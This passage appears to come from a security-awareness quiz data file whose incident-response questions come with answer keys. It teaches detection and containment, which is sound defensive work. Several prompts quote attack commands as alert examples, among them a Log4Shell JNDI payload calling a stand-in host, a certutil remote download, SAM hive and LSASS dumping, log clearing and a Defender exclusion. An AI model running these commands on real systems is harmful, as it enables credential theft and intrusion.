      body: "Thank you to everyone who used the Report Phish button during this week's awareness exercise. No further action required.",
      answer: "Legitimate",
      why: "Authentic wrap-up message from the internal SOC domain with zero links."
    }
  ],
  breach: [
    {
      prompt: "EDR alerts show a workstation actively encrypting files with a '.locked' extension and spawning vssadmin.exe to delete shadow copies. What is your FIRST containment step?",
      options: [
        "Isolate the host from the network via EDR",
        "Reboot the workstation into Safe Mode",
        "Delete the encrypted files and run Windows Update",
        "Email the user asking what links they clicked"
      ],
      answer: "Isolate the host from the network via EDR",
      why: "Network isolation immediately stops ransomware from spreading laterally across SMB shares while preserving volatile memory."
    },
    {
      prompt: "A developer accidentally pushed a live AWS IAM Secret Access Key to a public GitHub repository 5 minutes ago. What should you do FIRST?",
      options: [
        "Revoke/deactivate the IAM key immediately and check CloudTrail",
        "Delete the Git commit and force-push",
        "Make the GitHub repository private",
        "Wait to see if AWS sends a billing alert"
      ],
      answer: "Revoke/deactivate the IAM key immediately and check CloudTrail",
      why: "Bots scrape public commits within seconds; making the repo private or rewriting Git history does not invalidate a leaked key."
    },
    {
      prompt: "SIEM logs show 4,500 failed SSH login attempts from a single foreign IP against a bastion host, followed by ONE successful login as 'deploy'. What is the immediate priority?",
      options: [
        "Block the IP, disable the 'deploy' account, and kill active sessions",
        "Change the SSH port from 22 to 2222 next week",
        "Enable verbose logging and monitor for 24 hours",
        "Run a vulnerability scan on the bastion host"
      ],
      answer: "Block the IP, disable the 'deploy' account, and kill active sessions",
      why: "The attacker already succeeded; you must terminate their active session and lock the compromised account right away."
    },
    {
      prompt: "An employee reports clicking a phishing link and entering their SSO password, then approving an unexpected MFA push notification. What is your first action?",
      options: [
        "Revoke all active SSO sessions/tokens and reset their password",
        "Run an antivirus scan on their phone",
        "Add the phishing domain to spam filters only",
        "Ask the user to change their password tomorrow"
      ],
      answer: "Revoke all active SSO sessions/tokens and reset their password",
      why: "Resetting a password alone often leaves existing OAuth/session cookies active; you must explicitly revoke active sessions."
    },
    {
      prompt: "WAF alerts show a web server receiving payloads containing '${jndi:ldap://evil.com}' in the User-Agent header, followed by outbound LDAP connections from the server. What happened?",
      options: [
        "Log4Shell (Log4j) JNDI injection exploitation",
        "SQL Injection dumping the user table",
        "Cross-Site Request Forgery (CSRF)",
        "ARP spoofing on the local VLAN"
      ],
      answer: "Log4Shell (Log4j) JNDI injection exploitation",
      why: "The '${jndi:ldap://...}' string in headers with outbound LDAP callbacks is the hallmark of CVE-2021-44228 (Log4Shell)."
    },
    {
      prompt: "A critical zero-day vulnerability is announced for your internet-facing VPN appliance, and no vendor patch exists yet. What is the best immediate mitigation?",
      options: [
        "Apply vendor workarounds, restrict management interfaces, and tighten ACLs",
        "Turn off logging to save CPU cycles",
        "Wait until the patch is released next month",
        "Disable MFA so users can reconnect faster"
      ],
      answer: "Apply vendor workarounds, restrict management interfaces, and tighten ACLs",
      why: "When no patch exists, compensating controls like disabling vulnerable features and restricting access reduce the attack surface."
    },
    {
      prompt: "During an investigation, you find a rogue scheduled task on a Windows server running PowerShell with '-EncodedCommand' every 15 minutes. Which incident response phase are you in when removing it?",
      options: [
        "Eradication",
        "Preparation",
        "Identification",
        "Lessons Learned"
      ],
      answer: "Eradication",
      why: "Removing persistence mechanisms like malicious scheduled tasks is part of Eradication after containment."
    },
    {
      prompt: "DNS logs reveal a workstation making thousands of TXT record queries to 'data.sub1.sub2.c2tunnel.net' with long base64-encoded subdomains. What is occurring?",
      options: [
        "DNS tunneling / data exfiltration",
        "Normal Windows Update delivery",
        "DHCP lease renewal",
        "NTP clock synchronization"
      ],
      answer: "DNS tunneling / data exfiltration",
      why: "High-volume, high-entropy subdomains querying TXT records is classic DNS tunneling for C2 or exfiltration."
    },
    {
      prompt: "An attacker compromises a low-privilege web service account and uses 'sudo -l' to discover they can run '/usr/bin/vim' as root without a password. What technique is this?",
      options: [
        "Privilege Escalation",
        "Initial Access",
        "Reconnaissance",
        "Resource Development"
      ],
      answer: "Privilege Escalation",
      why: "Abusing misconfigured sudo permissions to move from a service user to root is Privilege Escalation."
    },
    {
      prompt: "Your public-facing e-commerce site is hit with 120 Gbps of UDP traffic saturating your ISP link. Which control best mitigates this?",
      options: [
        "Upstream ISP/CDN DDoS scrubbing and traffic filtering",
        "Enforcing stronger password complexity",
        "Enabling host-based disk encryption",
        "Running an internal vulnerability scan"
      ],
      answer: "Upstream ISP/CDN DDoS scrubbing and traffic filtering",
      why: "Volumetric bandwidth saturation must be absorbed upstream before it reaches your local firewall."
    },
    {
      prompt: "You discover an unauthorized inbox rule on a CFO's email account that forwards all emails containing 'invoice' or 'wire' to an external address. What does this indicate?",
      options: [
        "Business Email Compromise (BEC) reconnaissance/interception",
        "A corrupted Outlook profile",
        "Normal calendar delegation",
        "An expired TLS certificate"
      ],
      answer: "Business Email Compromise (BEC) reconnaissance/interception",
      why: "Attackers set stealth forwarding rules on executive mailboxes to monitor financial threads and hijack payments."
    },
    {
      prompt: "A forensic investigator needs to image a compromised server's hard drive for potential legal proceedings. What must be done to preserve evidentiary integrity?",
      options: [
        "Use a hardware write-blocker and compute cryptographic hashes (SHA-256)",
        "Copy the files onto a USB flash drive using File Explorer",
        "Run antivirus cleanup before imaging",
        "Compress the C: drive into a ZIP archive on the same disk"
      ],
      answer: "Use a hardware write-blocker and compute cryptographic hashes (SHA-256)",
      why: "Write-blockers prevent altering timestamps/sectors, and hashes prove the forensic image matches the original."
    },
    {
      prompt: "EDR flags 'lsass.exe' being accessed by an unsigned binary 'procdump64.exe' in C:\\Temp. What is the attacker attempting?",
      options: [
        "Credential dumping from memory",
        "Clearing Windows Event Logs",
        "Creating a local firewall rule",
        "Defragmenting the system drive"
      ],
      answer: "Credential dumping from memory",
      why: "Dumping LSASS memory extracts NTLM hashes and Kerberos tickets for credential theft."
    },
    {
      prompt: "A security analyst notices outbound SMB (port 445) connections from an internal workstation to 50 different internal workstations within 10 seconds. What is this behavior?",
      options: [
        "Internal network scanning / lateral movement",
        "Standard web browsing",
        "Routine DNS resolution",
        "Cloud backup synchronization"
      ],
      answer: "Internal network scanning / lateral movement",
      why: "Workstations rarely initiate rapid SMB sweeps across dozens of peers; this indicates worm propagation or lateral scanning."
    },
    {
      prompt: "An S3 bucket containing customer PII was mistakenly set to 'Public Read' for 3 days. How do you determine if anyone accessed the files?",
      options: [
        "Review S3 Server Access Logs or AWS CloudTrail data events",
        "Check local Windows Event Viewer",
        "Run nmap against the S3 bucket URL",
        "Enable MFA Delete and assume no one saw it"
      ],
      answer: "Review S3 Server Access Logs or AWS CloudTrail data events",
      why: "S3 access logs and CloudTrail object-level logs record GET requests and source IPs."
    },
    {
      prompt: "A user plugs an unknown USB drive found in the parking lot into their corporate laptop, and it immediately types keystrokes opening PowerShell. What attack is this?",
      options: [
        "BadUSB / HID spoofing attack",
        "SQL Injection",
        "BGP Hijacking",
        "Clickjacking"
      ],
      answer: "BadUSB / HID spoofing attack",
      why: "Malicious USB devices emulate Human Interface Devices (keyboards) to inject automated commands at superhuman speed."
    },
    {
      prompt: "After containing and eradicating a malware outbreak, what must happen before returning affected systems to production?",
      options: [
        "Restore from clean verified backups, patch the root cause, and monitor closely",
        "Immediately reconnect all machines without changing passwords",
        "Delete all SIEM logs to start fresh",
        "Disable EDR so production apps run faster"
      ],
      answer: "Restore from clean verified backups, patch the root cause, and monitor closely",
      why: "Recovery requires rebuilding/restoring clean systems and closing the initial entry vector so re-infection doesn't happen."
    },
    {
      prompt: "Security logs show a single user account authenticating from New York at 10:02 AM and from London at 10:09 AM using the same browser user-agent. What is this called?",
      options: [
        "Impossible travel",
        "Split-tunnel VPN",
        "Round-robin DNS",
        "Port forwarding"
      ],
      answer: "Impossible travel",
      why: "Authenticating from two geographically distant locations within an impossible transit window signals stolen credentials or session cookies."
    },
    {
      prompt: "A web application's database error message 'You have an error in your SQL syntax' appears on the live login page when a single quote (') is entered. What is the fastest protective measure while developers fix the code?",
      options: [
        "Deploy a WAF virtual patch rule blocking SQLi patterns",
        "Disable HTTPS on the web server",
        "Grant the web app database 'sa' privileges",
        "Hide the URL bar in CSS"
      ],
      answer: "Deploy a WAF virtual patch rule blocking SQLi patterns",
      why: "Virtual patching at the WAF blocks malicious SQL characters immediately while developers implement parameterized queries."
    },
    {
      prompt: "Following a major security incident, the team holds a structured meeting to review what worked, what failed, and how to update playbooks. Which phase is this?",
      options: [
        "Post-Incident Activity / Lessons Learned",
        "Containment",
        "Detection & Analysis",
        "Weaponization"
      ],
      answer: "Post-Incident Activity / Lessons Learned",
      why: "Documenting timelines, root causes, and improvements occurs in the Post-Incident / Lessons Learned phase."
    }
      ,{
      prompt: "EDR detects 'reg.exe save hklm\\sam C:\\Windows\\Temp\\sam.save' followed by 'system.save'. What is the attacker doing?",
      options: [
        "Dumping local Windows password hashes from the registry",
        "Backing up printer driver settings",
        "Repairing corrupted Windows Update keys",
        "Enabling BitLocker drive encryption"
      ],
      answer: "Dumping local Windows password hashes from the registry",
      why: "Saving the SAM and SYSTEM registry hives allows offline extraction of local NTLM password hashes."
    },
    {
      prompt: "CloudTrail shows an EC2 instance role suddenly calling 'iam:CreateUser' and 'iam:AttachUserPolicy' for AdministratorAccess. What likely happened?",
      options: [
        "Server-Side Request Forgery (SSRF) stole credentials from IMDS",
        "An AWS auto-scaling group added a healthy node",
        "CloudWatch triggered a routine billing alarm",
        "S3 lifecycle rules archived old logs"
      ],
      answer: "Server-Side Request Forgery (SSRF) stole credentials from IMDS",
      why: "Attackers exploit SSRF to query the EC2 Instance Metadata Service (169.254.169.254) and escalate privileges with the instance's IAM role."
    },
    {
      prompt: "A Kubernetes pod running an outdated web app spawns '/bin/sh' and mounts '/var/run/docker.sock' from the host node. What is the immediate risk?",
      options: [
        "Container escape to full root control of the host node",
        "DNS cache poisoning on external resolvers",
        "Exhaustion of available SSL certificates",
        "Automatic deletion of cloud billing history"
      ],
      answer: "Container escape to full root control of the host node",
      why: "Access to the host's Docker socket allows creating a privileged container mounted to the host filesystem."
    },
    {
      prompt: "Active Directory telemetry shows a single user account requesting Kerberos TGS tickets for 45 different service principal names (SPNs) within 3 seconds. What attack is underway?",
      options: [
        "Kerberoasting",
        "Golden Ticket forgery",
        "SYN flood denial of service",
        "BGP route hijacking"
      ],
      answer: "Kerberoasting",
      why: "Rapidly requesting TGS tickets for multiple SPNs allows an attacker to crack service account passwords offline."
    },
    {
      prompt: "Your API gateway logs show a user incrementing '/api/v1/invoices/1041' to '/api/v1/invoices/1042', '1043', and '1044' while successfully downloading other customers' PDFs. What vulnerability is being exploited?",
      options: [
        "Broken Object Level Authorization (BOLA / IDOR)",
        "Cross-Site Request Forgery (CSRF)",
        "Server-Side Template Injection (SSTI)",
        "XML External Entity (XXE) injection"
      ],
      answer: "Broken Object Level Authorization (BOLA / IDOR)",
      why: "Failing to verify that the authenticated user owns the requested object ID lets attackers enumerate records."
    },
    {
      prompt: "An employee gives notice they are joining a direct competitor and downloads 14 GB of proprietary CAD schematics to a personal Google Drive at 11:30 PM. What is your FIRST step?",
      options: [
        "Suspend account/revoke sessions and preserve DLP/cloud audit logs",
        "Confront the employee in person without notifying HR or Legal",
        "Format the employee's workstation immediately",
        "Post the incident details in the public company Slack"
      ],
      answer: "Suspend account/revoke sessions and preserve DLP/cloud audit logs",
      why: "Insider data theft requires halting ongoing exfiltration while preserving forensic evidence for HR and Legal."
    },
    {
      prompt: "A Linux web server's '/etc/ld.so.preload' file was modified to point to '/dev/shm/.libnet.so'. What persistence technique is this?",
      options: [
        "Shared library hijacking / userland rootkit",
        "Cron job scheduling",
        "SSH authorized_keys injection",
        "Systemd timer unit creation"
      ],
      answer: "Shared library hijacking / userland rootkit",
      why: "'/etc/ld.so.preload' forces every dynamically linked program to load the attacker's malicious shared library first."
    },
    {
      prompt: "During triage, you find an attacker ran 'wevtutil cl Security' and 'wevtutil cl System' on a domain controller. Where can you still find evidence of their lateral movement?",
      options: [
        "Centralized SIEM logs, Sysmon logs, and endpoint network telemetry",
        "Nowhere—clearing those two logs erases all network history",
        "The workstation's Recycle Bin",
        "Browser autocomplete cache"
      ],
      answer: "Centralized SIEM logs, Sysmon logs, and endpoint network telemetry",
      why: "Off-host SIEM forwarding and operational logs like Sysmon/Firewall logs remain intact even if local Windows logs are wiped."
    },
    {
      prompt: "A newly installed npm package in your CI/CD build pipeline makes an outbound HTTP POST containing 'process.env' variables to an unfamiliar IP. What happened?",
      options: [
        "Supply-chain dependency confusion / malicious package compromise",
        "Standard npm registry health check",
        "TLS certificate pinning validation",
        "Automated unit test coverage reporting"
      ],
      answer: "Supply-chain dependency confusion / malicious package compromise",
      why: "Malicious open-source packages frequently exfiltrate CI/CD environment secrets like AWS keys and npm tokens during install."
    },
    {
      prompt: "EDR alerts on 'certutil.exe -urlcache -split -f http://192.0.2 C:\\Users\\Public\\a.dll'. What is certutil being abused for?",
      options: [
        "Living-off-the-Land (LOLBin) ingress tool transfer",
        "Renewing an expired internal TLS certificate",
        "Encrypting the user's Documents folder",
        "Repairing corrupted Active Directory schemas"
      ],
      answer: "Living-off-the-Land (LOLBin) ingress tool transfer",
      why: "Attackers abuse built-in signed Windows utilities like certutil.exe to download malicious payloads without bringing their own downloader."
    },
    {
      prompt: "A healthcare clinic's EHR database is encrypted by ransomware, and attackers demand $500,000 while threatening to publish patient records. What regulatory obligation is triggered alongside technical recovery?",
      options: [
        "HIPAA breach notification assessment and legal counsel engagement",
        "Publishing the ransom note on social media",
        "Paying the ransom from an employee's personal card",
        "Turning off all patient monitors permanently"
      ],
      answer: "HIPAA breach notification assessment and legal counsel engagement",
      why: "Double-extortion ransomware involving ePHI triggers statutory breach notification timelines under HIPAA."
    },
    {
      prompt: "Network flow logs show an internal IoT security camera initiating outbound TLS connections every 60.00 seconds to a newly registered domain. What is this pattern called?",
      options: [
        "Command-and-Control (C2) beaconing",
        "DHCP lease broadcast",
        "Spanning Tree Protocol election",
        "DNS zone transfer"
      ],
      answer: "Command-and-Control (C2) beaconing",
      why: "Fixed-interval periodic outbound connections from an IoT device strongly indicate C2 check-ins."
    },
    {
      prompt: "An attacker compromises a service principal in Azure/Entra ID and adds a new client secret to it. Why is this dangerous even after you reset user passwords?",
      options: [
        "The attacker retains programmatic API access via the rogue app secret",
        "It disables local BitLocker on all laptops",
        "It rewrites BIOS firmware across the subnet",
        "It forces all DNS queries to use IPv6"
      ],
      answer: "The attacker retains programmatic API access via the rogue app secret",
      why: "Adding a secondary credential to an enterprise app or service principal provides persistent, password-independent access."
    },
    {
      prompt: "A user reports their browser repeatedly prompts for NTLM authentication when visiting an internal SharePoint page that was defaced with an external image tag '<img src=\"file://198.51.100.9/a.png\">'. What is the attacker capturing?",
      options: [
        "NetNTLMv2 password hashes via SMB authentication coercion",
        "Plaintext credit card numbers from Chrome autofill",
        "Wi-Fi WPA3 pre-shared keys",
        "Hardware TPM endorsement keys"
      ],
      answer: "NetNTLMv2 password hashes via SMB authentication coercion",
      why: "Forcing Windows to connect to a remote SMB share sends the user's NetNTLMv2 challenge/response hash for offline cracking or relaying."
    },
    {
      prompt: "You discover an unauthorized 'authorized_keys' entry in '/root/.ssh/' on a production database server. After removing the key, what else MUST you check?",
      options: [
        "Other servers sharing SSH keys, cron jobs, systemd services, and active processes",
        "Only the monitor brightness settings",
        "Whether the server's mouse driver is up to date",
        "Local browser bookmarks"
      ],
      answer: "Other servers sharing SSH keys, cron jobs, systemd services, and active processes",
      why: "Attackers rarely leave only one persistence backdoor and often pivot using keys found on the compromised host."
    },
    {
      prompt: "WAF logs show a single IP sending 15,000 POST requests/minute to '/api/login' using a list of leaked email/password pairs from another breach. What attack is this?",
      options: [
        "Credential stuffing",
        "Password spraying",
        "ARP cache poisoning",
        "Session fixation"
      ],
      answer: "Credential stuffing",
      why: "Testing known username-password pairs from third-party breaches at high speed is credential stuffing."
    },
    {
      prompt: "An attacker tests one single password ('Winter2026!') across 2,500 corporate email accounts once every 45 minutes. Why do they space out the attempts?",
      options: [
        "Password spraying to evade account lockout thresholds",
        "To warm up the SMTP mail relay queue",
        "Because Kerberos tickets expire every 45 minutes",
        "To avoid triggering DHCP lease exhaustion"
      ],
      answer: "Password spraying to evade account lockout thresholds",
      why: "Trying one common password across many accounts slowly avoids locking out individual users."
    },
    {
      prompt: "During a breach, you need to collect RAM from a compromised Windows laptop before shutting it down. Why is memory capture critical?",
      options: [
        "It holds decrypted payloads, network sockets, and injected code that never touch disk",
        "It permanently erases malware from the motherboard",
        "It automatically patches the Windows kernel",
        "It converts NTFS partitions to FAT32"
      ],
      answer: "It holds decrypted payloads, network sockets, and injected code that never touch disk",
      why: "Fileless malware and active encryption keys reside in volatile memory and vanish upon reboot."
    },
    {
      prompt: "A cloud storage bucket policy was altered to allow 'Principal: *' with 's3:GetObject'. Which security principle was violated?",
      options: [
        "Principle of Least Privilege",
        "Separation of Duties",
        "Non-Repudiation",
        "Defense in Depth"
      ],
      answer: "Principle of Least Privilege",
      why: "Granting wildcard public read access violates least privilege by exposing resources to unauthorized principals."
    },
    {
      prompt: "EDR flags 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\dump.bin full'. Which process is PID 644 almost certainly?",
      options: [
        "lsass.exe",
        "notepad.exe",
        "calc.exe",
        "spoolsv.exe"
      ],
      answer: "lsass.exe",
      why: "Abusing comsvcs.dll's MiniDump export is a well-known LOLBin technique to dump LSASS process memory."
    },
    {
      prompt: "An attacker gains access to a build server and modifies a software update binary before it is signed with your company's valid code-signing certificate. What must you do once discovered?",
      options: [
        "Revoke the compromised code-signing certificate, rebuild from clean source, and notify customers",
        "Simply rename the installer file and re-upload it",
        "Keep using the certificate until its normal expiration date",
        "Disable HTTPS on the download server"
      ],
      answer: "Revoke the compromised code-signing certificate, rebuild from clean source, and notify customers",
      why: "Any binary signed by a compromised certificate can be trusted by OS Gatekeeper/SmartScreen controls until the cert is revoked."
    },
    {
      prompt: "A user approves an OAuth consent prompt for a third-party app named 'MailCleaner' which requests 'Mail.ReadWrite' and 'MailboxSettings.ReadWrite'. How do you remediate this?",
      options: [
        "Revoke the enterprise application's OAuth grant/consent in the identity provider",
        "Clear the user's browser cookies only",
        "Reinstall Microsoft Word on the user's PC",
        "Change the user's desktop wallpaper"
      ],
      answer: "Revoke the enterprise application's OAuth grant/consent in the identity provider",
      why: "OAuth tokens persist independently of user passwords and browser sessions until explicitly revoked in Entra ID / Google Workspace."
    },
    {
      prompt: "Firewall logs show an internal database server attempting to open outbound SSH (port 22) connections to an external IP in Eastern Europe. What control would have prevented this?",
      options: [
        "Strict egress filtering blocking unauthorized outbound connections from database subnets",
        "Enabling pop-up blockers in Chrome",
        "Increasing password minimum length to 14 characters",
        "Disabling ICMP ping responses"
      ],
      answer: "Strict egress filtering blocking unauthorized outbound connections from database subnets",
      why: "Production database servers should have no direct outbound internet access."
    },
    {
      prompt: "Security monitoring detects an attacker creating a new Active Directory user and adding it to 'Domain Admins', followed by deleting it 2 minutes later after minting a KRBTGT ticket. What persistence is this?",
      options: [
        "Golden Ticket attack",
        "Pass-the-Cookie",
        "DNS Sinkholing",
        "MAC Flooding"
      ],
      answer: "Golden Ticket attack",
      why: "Compromising the KRBTGT account hash lets attackers forge arbitrary TGTs valid for years, even after temporary admin accounts are deleted."
    },
    {
      prompt: "A web server is compromised via an unauthenticated file upload vulnerability that allowed uploading 'shell.php' into '/uploads/'. What is the permanent code-level fix?",
      options: [
        "Validate file types server-side, rename files randomly, and store uploads outside web execution paths",
        "Check the file extension using JavaScript in the browser only",
        "Hide the '/uploads/' link from the homepage navigation",
        "Change the upload button color"
      ],
      answer: "Validate file types server-side, rename files randomly, and store uploads outside web execution paths",
      why: "Client-side checks are trivially bypassed; disabling script execution in upload directories stops web shells."
    },
    {
      prompt: "During an incident, executives demand an immediate root-cause report 15 minutes after containment begins. How should the IR lead respond?",
      options: [
        "Provide verified facts known so far, set regular update intervals, and avoid premature speculation",
        "Guess the most likely threat actor so executives are satisfied",
        "Ignore executive communications until next week",
        "Pause containment to write a 30-page formal report"
      ],
      answer: "Provide verified facts known so far, set regular update intervals, and avoid premature speculation",
      why: "Clear, factual status updates build trust without locking the team into inaccurate early assumptions."
    },
    {
      prompt: "An attacker exploits an XXE (XML External Entity) flaw in a legacy SOAP API endpoint to read '/etc/passwd' and AWS credentials. What parser setting fixes XXE?",
      options: [
        "Disable external entity resolution and DTD processing in the XML parser",
        "Switch from HTTP to FTP",
        "Increase the XML payload size limit to 100 MB",
        "Enable directory indexing on Apache"
      ],
      answer: "Disable external entity resolution and DTD processing in the XML parser",
      why: "Disabling Document Type Definitions (DTDs) completely neutralizes XXE file disclosure and SSRF."
    },
    {
      prompt: "You find a rogue Raspberry Pi plugged into an open Ethernet jack in a conference room running Responder and capturing LLMNR/NBT-NS hashes. What network control blocks unauthorized devices on switch ports?",
      options: [
        "IEEE 802.1X port-based network access control",
        "Split-horizon DNS",
        "NAT overload (PAT)",
        "Port forwarding"
      ],
      answer: "IEEE 802.1X port-based network access control",
      why: "802.1X authenticates devices via certificates/credentials before granting switch port network access."
    },
    {
      prompt: "A ransomware group exfiltrated 200 GB of data before encrypting servers. Even though you have clean offline backups and refuse to pay, what risk remains?",
      options: [
        "Extortion / public leak of sensitive corporate or customer data",
        "The offline backups will automatically self-destruct",
        "Your ISP will permanently revoke your IP block",
        "CPU clock speeds will stay throttled"
      ],
      answer: "Extortion / public leak of sensitive corporate or customer data",
      why: "Double-extortion attackers monetize stolen data through leak sites and regulatory pressure even when backups restore availability."
    },
    {
      prompt: "EDR alerts that 'msbuild.exe' spawned from a suspicious folder and initiated network connections. Why do attackers use msbuild.exe?",
      options: [
        "It can compile and execute inline C# shellcode from an XML project file without touching PowerShell",
        "It repairs corrupted Outlook PST files",
        "It compresses Windows Event Logs",
        "It updates GPU drivers silently"
      ],
      answer: "It can compile and execute inline C# shellcode from an XML project file without touching PowerShell",
      why: "MSBuild is a trusted Microsoft binary capable of executing inline tasks directly in memory."
    },
    {
      prompt: "A SaaS application's webhook endpoint accepts unverified JSON payloads from any IP, allowing an attacker to spoof 'payment.succeeded' events. How do you secure webhooks?",
      options: [
        "Verify cryptographic HMAC signatures on incoming webhook headers",
        "Change the webhook URL to use HTTP instead of HTTPS",
        "Accept only GET requests with query strings",
        "Disable rate limiting on the API"
      ],
      answer: "Verify cryptographic HMAC signatures on incoming webhook headers",
      why: "Validating the shared-secret HMAC signature proves the webhook genuinely originated from the provider."
    },
    {
      prompt: "Telemetry shows an attacker using 'nltest /domain_trusts' and 'net group \"Domain Admins\" /domain' on a compromised workstation. Which MITRE ATT&CK tactic does this represent?",
      options: [
        "Discovery",
        "Impact",
        "Exfiltration",
        "Initial Access"
      ],
      answer: "Discovery",
      why: "Enumerating domain trusts and privileged groups maps out the environment during the Discovery phase."
    },
    {
      prompt: "A user's session token is stolen via an XSS vulnerability on a subdomain ('company.com') and used to hijack their account on 'company.com'. Which cookie attribute prevents JavaScript from reading session cookies?",
      options: [
        "HttpOnly",
        "Max-Age",
        "Path=/",
        "Domain=.company.com"
      ],
      answer: "HttpOnly",
      why: "The 'HttpOnly' flag blocks client-side scripts (document.cookie) from accessing sensitive session cookies."
    },
    {
      prompt: "CloudTrail shows 'DeleteBucketEncryption' and 'PutBucketPolicy' followed by rapid 'GetObject' calls from an anonymous Tor exit node. What is happening?",
      options: [
        "Automated cloud storage exposure and bulk data theft",
        "Normal CDN edge caching",
        "Scheduled disaster recovery failover",
        "Cross-region read-replica syncing"
      ],
      answer: "Automated cloud storage exposure and bulk data theft",
      why: "Making a bucket public and immediately downloading objects via Tor is active cloud data exfiltration."
    },
    {
      prompt: "An attacker gains access to a jump host and uses 'ssh -D 9050 user@jump' to route scanning tools into your internal private subnet. What technique is this?",
      options: [
        "SOCKS proxy pivoting / tunneling",
        "MAC address spoofing",
        "DNS cache snooping",
        "SYN cookie generation"
      ],
      answer: "SOCKS proxy pivoting / tunneling",
      why: "SSH dynamic port forwarding (-D) creates a local SOCKS proxy to pivot traffic through a compromised host."
    },
    {
      prompt: "Your incident response team receives a threat intelligence feed containing 50 malicious IP addresses linked to an active campaign. What should you do FIRST in your SIEM?",
      options: [
        "Run a retrospective search across historical logs to see if any internal host already communicated with them",
        "Delete all firewall logs older than 1 hour",
        "Email the 50 IPs to every employee",
        "Reboot your core routers"
      ],
      answer: "Run a retrospective search across historical logs to see if any internal host already communicated with them",
      why: "Blocking IOCs stops future traffic, but retrospective hunting reveals whether a breach already occurred."
    },
    {
      prompt: "A developer stores a database password inside a Docker image layer, then deletes the file in a subsequent 'RUN rm' Dockerfile instruction before pushing to Docker Hub. Is the secret safe?",
      options: [
        "No—previous image layers remain inspectable in the image history",
        "Yes—'RUN rm' permanently wipes all prior Docker layers",
        "Yes—Docker Hub automatically encrypts all environment variables",
        "Only if the image is tagged 'latest'"
      ],
      answer: "No—previous image layers remain inspectable in the image history",
      why: "Docker images are union filesystems; files deleted in later layers can still be extracted from earlier layers."
    },
    {
      prompt: "Windows Defender logs show an attacker added 'C:\\Users\\Public' to the Windows Defender exclusion path list via PowerShell ('Add-MpPreference -ExclusionPath'). Why did they do this?",
      options: [
        "Impair Defenses so payloads dropped in C:\\Users\\Public are not scanned",
        "Speed up Microsoft Excel macros for finance",
        "Free up disk space on the C: drive",
        "Enable Windows Sandbox mode"
      ],
      answer: "Impair Defenses so payloads dropped in C:\\Users\\Public are not scanned",
      why: "Adding folder exclusions blinds endpoint antivirus to malware staged in that directory."
    },
    {
      prompt: "A web application suffers from Server-Side Request Forgery (SSRF) where users can input any URL to fetch a profile avatar. Which destination IP range MUST be blocked at the application/network layer?",
      options: [
        "Loopback (127.0.0.0/8), RFC1918 private IPs, and link-local metadata (169.254.169.254)",
        "Public CDN IP addresses only",
        "Root DNS servers (a.root-servers.net)",
        "NTP pool servers"
      ],
      answer: "Loopback (127.0.0.0/8), RFC1918 private IPs, and link-local metadata (169.254.169.254)",
      why: "Blocking internal and link-local metadata addresses prevents SSRF from pivoting into internal services or cloud credentials."
    },
    {
      prompt: "During a tabletop exercise, your team realizes nobody knows who has legal authority to take the customer-facing production website offline during an active breach. Which IR element is missing?",
      options: [
        "Defined roles, responsibilities, and escalation/decision authority in the IR Plan",
        "A faster fiber internet connection",
        "More SIEM disk storage",
        "Updated antivirus definitions"
      ],
      answer: "Defined roles, responsibilities, and escalation/decision authority in the IR Plan",
      why: "Clear containment decision authority prevents costly hesitation during real incidents."
    },
    {
      prompt: "An attacker compromises a single-sign-on (SSO) identity provider admin account and registers a rogue SAML identity provider trust. What capability does this give them?",
      options: [
        "Golden SAML—forging authentication assertions to access any federated SaaS app as any user",
        "Bypassing physical badge readers at the front door",
        "Overclocking server CPUs remotely",
        "Decrypting hardware-backed TLS traffic on the wire"
      ],
      answer: "Golden SAML—forging authentication assertions to access any federated SaaS app as any user",
      why: "Controlling SAML signing keys or federation trusts lets attackers mint valid login tokens for any downstream SaaS application."
    },
    {
      prompt: "Sysmon logs show 'wmiprvse.exe' spawning 'cmd.exe' on 12 workstations simultaneously from an admin workstation IP. What is likely occurring?",
      options: [
        "Lateral movement via Windows Management Instrumentation (WMI)",
        "Normal Windows screensaver activation",
        "User changing their desktop background",
        "Local USB printer installation"
      ],
      answer: "Lateral movement via Windows Management Instrumentation (WMI)",
      why: "'wmiprvse.exe' spawning command shells across multiple hosts indicates remote WMI execution."
    },
    {
      prompt: "A critical production server is infected with a rootkit that hooks kernel system calls. Why is cleaning files with antivirus insufficient?",
      options: [
        "Kernel-level compromise cannot be trusted; the host must be wiped and rebuilt from clean media",
        "Antivirus only works on Linux systems",
        "Rootkits automatically uninstall themselves after 24 hours",
        "Rebuilding takes longer than editing the registry manually"
      ],
      answer: "Kernel-level compromise cannot be trusted; the host must be wiped and rebuilt from clean media",
      why: "Once kernel integrity is compromised, OS tools may lie about files and processes; full bare-metal/VM rebuild is required."
    },
    {
      prompt: "An attacker uses 'arp-scan' and sends spoofed ARP replies claiming their MAC address owns the default gateway IP. What attack is in progress?",
      options: [
        "ARP Spoofing / On-Path (Man-in-the-Middle) interception",
        "DNS Amplification DDoS",
        "SQL Injection",
        "Kerberoasting"
      ],
      answer: "ARP Spoofing / On-Path (Man-in-the-Middle) interception",
      why: "Poisoning local ARP caches redirects LAN traffic through the attacker's machine."
    },
    {
      prompt: "You discover a hardcoded Stripe secret key ('sk_live_...') inside a public mobile app APK file. Beyond rotating the key immediately, how should mobile apps interact with paid APIs?",
      options: [
        "Route requests through a backend API server that holds secrets securely",
        "Base64-encode the secret key inside the mobile app",
        "Split the key across two variables in the mobile code",
        "Rename the variable from 'STRIPE_KEY' to 'TEMP_VAR'"
      ],
      answer: "Route requests through a backend API server that holds secrets securely",
      why: "Anything shipped inside a client binary (APK/IPA/JS) can be decompiled and extracted."
    },
    {
      prompt: "A user reports their mouse cursor moving on its own and opening banking tabs while they are away from their desk, though no malware is found by AV. What should you check?",
      options: [
        "Legitimate remote monitoring/management (RMM) tools like AnyDesk, ScreenConnect, or TeamViewer",
        "Monitor refresh rate settings",
        "HDMI cable shielding",
        "Keyboard battery level"
      ],
      answer: "Legitimate remote monitoring/management (RMM) tools like AnyDesk, ScreenConnect, or TeamViewer",
      why: "Threat actors increasingly install legitimate signed RMM software to maintain interactive GUI access without triggering AV."
    },
    {
      prompt: "An organization's password reset endpoint allows unlimited requests and returns 'Email sent' for valid accounts vs. 'User not found' for invalid ones. What flaw is this?",
      options: [
        "Account / Username Enumeration",
        "Buffer Overflow",
        "Race Condition",
        "Clickjacking"
      ],
      answer: "Account / Username Enumeration",
      why: "Different responses allow attackers to harvest valid employee email addresses for targeted phishing."
    },
    {
